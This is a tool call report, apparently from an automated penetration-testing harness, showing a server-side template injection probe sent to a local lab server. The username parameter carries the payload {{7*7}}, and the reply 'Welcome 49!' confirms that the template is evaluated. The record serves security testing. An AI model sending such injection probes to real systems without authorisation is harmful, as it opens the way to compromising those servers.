# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-1-1
- **Identifier**: ssti_username_param_probe
- **Call ID**: 3IwuaAYKLv1iJ8Q3bGjHtRAyj9l

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
keyword: "49"
method: GET
query-params: username={{7*7}}
redirect-times: 3
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32828/
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32828/)
[info] request packet (197 bytes):
GET /?username=%7B%7B7%2A7%7D%7D HTTP/1.1
Host: 127.0.0.1:32828
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


[info] remote 127.0.0.1:32828 is open
[info] dns: 534ns, connect: 284.024µs, server: 5.008329ms, total: 5.767913ms
[info] response: HTTP/1.1 200 OK (body size: 11)
[info] request packet [size:197] saved to /home/djx/yakit-projects/temp/http-request-3798525829.txt
[info] response packet [size:144] saved to /home/djx/yakit-projects/temp/http-response-3438336125.txt
[info] response packet (144 bytes):
HTTP/1.1 200 OK
date: Fri, 04 Dec 2026 09:46:51 GMT
server: uvicorn
content-type: text/html; charset=utf-8
Content-Length: 11

Welcome 49!
[info] searching keyword pattern: 49
[info] keyword match:
   4 | content-type: text/html; charset=utf-8
   5 | Content-Length: 11
   6 | 
   7 > Welcome 49!
                ^~

``````````

## STDERR

(empty)
